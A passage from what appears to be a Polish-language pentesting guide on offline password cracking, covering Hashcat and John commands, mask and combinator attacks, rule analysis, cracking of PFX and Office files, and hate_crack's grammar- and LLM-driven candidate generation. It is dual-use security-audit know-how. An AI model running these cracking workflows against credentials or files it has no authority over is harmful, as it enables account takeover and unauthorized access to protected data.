### Certyfikaty PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## Narzędzia

**Przykładowe hashe:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### Wordlists

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Narzędzia do generowania Wordlists**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Zaawansowany generator keyboard-walk z konfigurowalnymi znakami bazowymi, mapą klawiatury i trasami.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### Mutacje Johna

Odczytaj _**/etc/john/john.conf**_ i skonfiguruj go.

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Ataki Hashcat

- **Wordlist attack** (`-a 0`) z regułami

**Hashcat** zawiera już **folder z regułami**, ale możesz znaleźć [**inne interesujące reguły tutaj**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Wyjaśnij działanie plików reguł i przeanalizuj je

Reguły Hashcat wykonują opcode’y od lewej do prawej. Łatwo błędnie zinterpretować kolejność, gdy operacje działają na pozycji zero: `^e ^h ^t` dodaje na początku kolejno `e`, potem `h`, a następnie `t`, zmieniając w ten sposób `password` w `thepassword`. Podstawienia porównują bajty z uwzględnieniem wielkości liter, więc reguła taka jak `sa@` nie zmieni niczego, jeśli występuje w niej wielka litera `A`. Zanim poświęcisz czas GPU na nieznane reguły, przetestuj je na reprezentatywnych słowach bazowych zapisanych małymi i wielkimi literami oraz w mieszanej wielkości liter.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) może wyświetlić każdego pośredniego kandydata oraz podsumować rozkład opcode’ów w całym pliku reguł. Statyczne zliczenia opcode’ów pokazują, czy plik głównie dodaje znaki na końcu lub początku, podstawia je czy obcina. Nie dowodzą, że dana reguła złamie hasło, ale pomagają wybrać zestaw reguł dopasowany do zaobserwowanych wzorców haseł w populacji docelowej.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### Ogranicz redundantne reguły za pomocą logów debugowania

Tryb debugowania Hashcat zapisuje transformacje reguł oddzielnie od zwykłych komunikatów o stanie i wynikach. Tryb `4` zapisuje `baseword:rule:candidate`; tryb `5` dopisuje źródłową wordlistę. Zawsze jawnie ustawiaj `--debug-file`. W przeciwnym razie Hashcat otworzy `hashcat.debugfile` w katalogu profilu, a przekierowanie stdout przechwyci strumień konsoli zamiast tych zapisów. Pliki debugowania są otwierane w trybie dopisywania, więc przed nowym pomiarem usuń lub obróć poprzedni plik i zabezpiecz go, ponieważ zawiera słowa bazowe i kandydatów w postaci jawnego tekstu.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Użyj `frequency`, aby znaleźć najczęściej stosowane reguły, `basewords`, aby zmierzyć pokrycie różnych danych wejściowych, a `candidates`, aby policzyć różne wyniki. Ranking kandydatów to zwykle najlepszy punkt wyjścia do ograniczania zestawu, ponieważ często stosowana reguła nadal może sprowadzać wiele danych wejściowych do tych samych kandydatów. Skopiuj reguły o największej wartości do mniejszego pliku, uruchom je ponownie na pozostałych hashach i porównaj raporty z kolejnych uruchomień. Tryb `5` pokazuje również, czy każda źródłowa wordlista dostarcza przydatne basewords; wymuś analizę za pomocą `--debug-mode 4` lub `--debug-mode 5`, gdy dwukropki w danych utrudniają automatyczne wykrywanie.<sup>[[6]](#references)[[9]](#references)</sup>

- **Atak Wordlist combinator**

hashcat umożliwia **połączenie 2 wordlist w 1**.\
Jeśli pierwsza lista zawierałaby słowo **„hello”**, a druga dwa wiersze ze słowami **„world”** i **„earth”**, zostałyby wygenerowane słowa `helloworld` i `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Ataki kombinatoryczne sterowane gramatyką (przykład zaszyfrowanego dokumentu Office)

Hasło może być długie i zawierać znaki z kilku klas, a mimo to mieć małą **efektywną przestrzeń wyszukiwania**, jeśli jest zgodne ze znaną gramatyką. W przypadku zaszyfrowanego dokumentu Office uzyskanego podczas autoryzowanego audytu `office2john.py` wyodrębnia rekord weryfikacji hasła; umożliwia to lokalne sprawdzanie haseł bez blokad po nieudanych próbach logowania, ograniczeń szybkości ani MFA. Nie omija to szyfrowania dokumentu.<sup>[[2]](#references)[[5]](#references)</sup>

Usuń pole nazwy pliku dodawane przez John, aby Hashcat otrzymał tylko weryfikator:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Wybierz `-m` na podstawie wyodrębnionego prefiksu, a nie rozszerzenia pliku. Hashcat przypisuje `$office$*2007*`, `$office$*2010*` i `$office$*2013*` tryby `9400`, `9500` i `9600`; rekordy ze starszymi formatami `$oldoffice$0/$1` i `$oldoffice$3/$4` używają odpowiednio trybów `9700` i `9800`.<sup>[[3]](#references)</sup>

Jeśli informacje o ponownym użyciu haseł, zasadach, podpowiedziach lub osobach znających użytkownika ujawnią gramatykę taką jak `<word><number><optional !><word>`, przygotuj niezależnie wyliczalny prefiks jako lewy słownik. W tym przykładzie testowane są liczby od `0` do `99`; zastąp zakres i transformacje danymi z oceny.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Tryb ataku `1` w Hashcat dołącza każdą linię z prawego słownika do każdej linii z lewego słownika, więc pliki zawierające odpowiednio `L` i `R` linii tworzą `L × R` kandydatów przed zastosowaniem jakichkolwiek reguł. Poniższe polecenie jest przeznaczone konkretnie dla rekordu starszego formatu `$oldoffice$3/$4`; w przypadku innych formatów Office zmień tryb.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Ten wzorzec preprocessingu można zastosować do innych formatów weryfikowalnych offline: wyliczaj tylko prawdopodobne warianty wielkości liter, dat, separatorów, cyfr lub znaków interpunkcyjnych dla jednego komponentu, a następnie połącz go z pozostałym komponentem, zamiast brute-force’ować pełną nominalną długość.<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### Weryfikuj pliki `.hcmask` przed uruchomieniem

Nieprawidłowy wiersz może zginąć wśród poprawnych masek, dlatego przed rozpoczęciem ataku zweryfikuj cały plik i oszacowaną przestrzeń kluczy. HashcatRosetta wskazuje błędny wiersz i zwraca niezerowy status, gdy którakolwiek maska jest nieprawidłowa, dzięki czemu sprawdzenie nadaje się do użycia w skryptach lub CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Nie normalizuj plików masek za pomocą ogólnych parserów CSV ani tekstu. Hashcat obsługuje niestandardowe zestawy znaków `?1`–`?8`, traktuje `#` jako komentarz tylko wtedy, gdy jest pierwszym bajtem, i usuwa sekwencje ucieczki z ukośnikiem odwrotnym w jednym przebiegu, zanim zinterpretuje tokeny `?`. Dlatego początkowe białe znaki przed `#` są danymi maski, a użycie sekwencji ucieczki może zmienić to, czy sekwencja jest literałem, czy tokenem zestawu znaków.<sup>[[6]](#references)[[9]](#references)</sup>

- Atak Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### Przebiegi Hashcat trenowane pod kątem celu z hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) koordynuje lokalne przebiegi Hashcat po uzyskaniu pliku z hashami i ustaleniu trybu Hashcat. Sam Hashcat trzeba zainstalować osobno. Sklonuj repozytorium wraz z submodułami, uruchom `make`, a następnie rozpocznij sesję interaktywną; przykładowy tryb `1000` oznacza NTLM i nie jest uniwersalną wartością domyślną. W istniejących klonach przed użyciem opcji PCFG i PRINCE-LING uruchom `git submodule update --init --recursive`.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Naucz gramatykę na podstawie odzyskanych tekstów jawnych.** Najpierw wykonaj przebieg słownikowy/regułowy, a następnie wytrenuj `pcfg_cracker` na tekstach jawnych istotnych dla celu. Ustaw `pcfgRuleset` w `config.json` na wytrenowany zestaw reguł i wybierz PCFG (menu `20`), aby przesyłać do Hashcat prawdopodobne struktury, albo PRINCE-LING (`21`), aby utworzyć bazową listę PRINCE kierowaną gramatyką. Ogranicz liczbę kandydatów generowanych przez oba narzędzia za pomocą `pcfgMaxCandidates` i `pcfgPrinceLingMaxCandidates`; hate_crack nie trenuje gramatyki za Ciebie. PCFG uczy się prawdopodobieństwa struktur, takich jak słowo bazowe z cyframi i symbolami, w odróżnieniu od stałej gramatyki z [przykładu użycia combinatora](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Wyprowadzaj reguły wstecz ze znanych haseł.** Spoonman (menu `22`) przyjmuje korpus plaintextów, w tym niepusty plik `.out` bieżącej sesji, i wyprowadza basewords z małych liter oraz reguły Hashcat odtwarzające zaobserwowane hasła. Uszeregowuje reguły według liczby haseł z korpusu, które odtwarzają. Zacznij od poziomu pokrycia 50% z najwyższymi wynikami i rozszerzaj go tylko wtedy, gdy dodatkowy keyspace jest uzasadniony; połącz wyprowadzone basewords z innymi odpowiednimi wordlistami, jeśli pokrycie ogranicza brakujący rdzeń, a nie mutacja. Hashcat przyjmuje maksymalnie 31 funkcji na regułę, a alfabet pozycji obejmuje tylko indeksy `0`–`35`; gdy hasła nie da się zakodować, Spoonman używa dosłownego baseworda i reguły no-op. Bardzo duże korpusy mogą przekroczyć limit licznika z ograniczoną pamięcią, więc sprawdź zgłoszone pokrycie, zamiast zakładać pełne odtworzenie. Przed samodzielnym ponownym użyciem wyników zapoznaj się z [działaniem reguł Hashcat](#explain-and-profile-rule-files).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Wybierz generator na podstawie dostępnych danych.** OMEN (`13`) uczy modelu przejść między znakami na podstawie listy haseł i wylicza kandydatów w kolejności prawdopodobieństwa, z limitem `omenMaxCandidates`. Markov brute force (`15`) może zamiast tego utworzyć tabelę `.hcstat2` na podstawie złamanych haseł w bieżącym pliku `.out` lub wybranej liście i testować przyrostowy zakres długości. Gdy wywiad o celu ma postać tekstu, a nie haseł, N-gram (`16`) przekazuje korpus, także w formacie gzip, do `ngramX.bin`; domyślna wielkość grupy wynosi trzy. To alternatywne metody, a nie trzy kopie tej samej listy kandydatów.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Rozszerzaj tylko niewielkie, wiarygodne pule.** Permutation (`17`) zmienia kolejność wszystkich znaków w każdym słowie wejściowym, więc nawet jedno ośmioznakowe słowo daje `8!` permutacji. Combipow (`19`) generuje niepuste kombinacje podzbiorów z krótkiej puli słów będących częściami hasła; `-s` wstawia spacje, a narzędzie odrzuca więcej niż 63 wiersze wejściowe. Combinator (`6`) może łączyć wiele wordlist z separatorami za pomocą `--sepFill`; zwykłe łączenie dwóch list jest opisane w [natywnym trybie combinator Hashcat](#hashcat-attacks) powyżej.<sup>[[13]](#references)[[14]](#references)</sup>

**Ustal budżet dla ataków wykorzystujących wyniki poprzednich prób.** Fingerprint (`5`) iteracyjnie rozszerza nowo złamane hasła, zwiększając długość fragmentów, zamiast ponownie rozszerzać cały korpus w każdej rundzie; próg keyspace kombinacji pomija zbyt dużą próbę `-a 1`. Hybrid (`7`) najpierw testuje tańsze ozdobniki `?s?d`, a następnie szersze maski `?a` z dopisywaniem na początku lub końcu; czas działania ogranicza `hcatHybridMaxRuntime`. Ma to znaczenie, ponieważ koszt próby hybrydowej to rozmiar wordlisty pomnożony przez przestrzeń maski, więc szeroka maska zastosowana do dużej listy może mieć znacznie większy koszt niż początkowe próby.<sup>[[13]](#references)[[14]](#references)</sup>

**Generuj kandydatów na podstawie odzyskanych haseł za pomocą lokalnego LLM.** Po tym, jak początkowa próba utworzy niepusty plik `<hashfile>.out`, atak LLM w hate_crack (menu główne `12`, podmenu **Cracked passwords** `3`) może wywnioskować charakterystyczne dla celu basewords, lata, sufiksy i wielkość liter, a następnie przekazać nowe kandydaty do Hashcat. Przy małych korpusach odzyskane plaintexty mogą zostać uwzględnione w promptcie modelu; większe korpusy są zamiast tego streszczane w postaci statystyk. Metoda ta uogólnia zaobserwowane konwencje, zamiast jedynie odtwarzać opisane wyżej stałe [reguły](#explain-and-profile-rule-files) lub [maski](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

Skonfiguruj już udostępniony lokalnie model Ollama w pliku `.env` hate_crack; narzędzie nie pobiera modelu automatycznie. `OLLAMA_NO_CLOUD=true` odrzuca modele oznaczone jako chmurowe oraz adresy zdalnych endpointów. Sam endpoint localhost nie wystarczy: Ollama może zdalnie przekazywać żądania do modelu `-cloud`, a prompty mogą zawierać odzyskane plaintexty lub statystyki korpusu. To ustawienie nadal dopuszcza endpointy w sieci prywatnej i nie wyklucza pośrednika transportowego, więc przed wysłaniem danych klienta zweryfikuj ścieżkę wnioskowania.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Porównaj uzyskane wyniki z tańszymi przebiegami opartymi na regułach, maskach i modelu wytrenowanym na celu, zanim przydzielisz większy budżet. Model generuje zgadywane hasła; Hashcat nadal sprawdza je względem hashy.<sup>[[13]](#references)[[14]](#references)</sup>

#### Tryby Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Cracking hashy Linuksa - plik /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Łamanie hashy Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Łamanie hashy popularnych aplikacji

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Wewnątrz GoBruteforcer: generowane przez AI domyślne ustawienia serwerów, słabe hasła i kampanie ukierunkowane na kryptowaluty](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Przykładowe hashe Hashcat i tryby Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Atak combinator w Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Planowanie spadkowe poświadczeń](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Repozytorium HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Implementacja pliku debugowania w Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Pomoc wiersza poleceń Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: odczytywanie kamienia z Rosetty do łamania haseł](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Repozytorium PCFG Cracker i sposób użycia](https://github.com/lakiw/pcfg_cracker)
- [11] [Repozytorium OMEN i przewodnik użytkownika](https://github.com/RUB-SysSec/OMEN)
- [12] [Oryginalny problem Spoonman i projekt wyprowadzania reguł](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Repozytorium hate_crack i dokumentacja ataków](https://github.com/trustedsec/hate_crack)
- [14] [Co nowego w hate_crack od wersji 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Polityka hate_crack dotycząca docelowego miejsca przetwarzania przez LLM](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Sposób użycia bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Samouczek bkcrack dotyczący znanego tekstu jawnego](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
